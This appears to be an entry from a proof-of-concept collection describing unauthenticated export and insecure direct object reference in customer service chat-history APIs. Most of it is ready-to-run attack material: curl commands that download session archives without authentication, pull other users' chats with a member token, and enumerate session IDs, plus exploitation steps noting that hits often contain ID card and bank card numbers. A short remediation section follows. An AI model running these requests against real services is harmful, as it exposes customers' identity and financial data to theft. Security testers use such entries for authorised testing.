---
title: Customer service chat history export unauthenticated (site-wide sessions and identity materials)
cve: none (business logic)
severity: high
cvss: 8.4
product: In-house customer service system (live chat / tickets / IM)
versions: any
ports: 80, 443
keywords: customer service, chat history, export, unauthenticated, session, im
entry: /api/cs/history/export  /api/im/sessions
verified: false
sources: compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
GET /api/cs/sessions?page=1
GET /api/cs/history?sessionId=
GET /api/cs/history/export?start=&end=
```

## Prerequisites

- Any member account (or fully unauthenticated).

## PoC

```bash
# 1) Try unauthenticated first
curl -s 'https://target/api/cs/history/export?startDate=2026-01-01&endDate=2026-01-31' -o /tmp/cs.zip -w '%{http_code} %{size_download}\n'
unzip -l /tmp/cs.zip | head
# Verdict: 200 and txt/csv conversations inside the zip = hit

# 2) Pull other users' sessions with a regular member token
curl -s 'https://target/api/cs/history?sessionId=10001' -H "Authorization: Bearer <t>" | head -c 300

# 3) Enumerate sessionId
for i in $(seq 10001 10010); do
  curl -s "https://target/api/cs/history?sessionId=$i" -H "Authorization: Bearer <t>" | head -c 80; echo
done
```

## Exploitation Steps

1. First try the export unauthenticated (most common);
2. Then enumerate sessionId with a regular token, check whether other users' phone numbers / ID document descriptions are included;
3. A hit means "site-wide customer service session leak" — often containing dictated ID card and bank card numbers;
4. Evidence: HTTP headers + zip listing (without expanding contents).

## Remediation and Mitigation

- Restrict export to super admins only + require second-factor authentication; filter sessions by agent/member ownership;
- Mask sensitive content (middle digits of phone numbers / card numbers).

## References

- OWASP API1/API5; CWE-639.
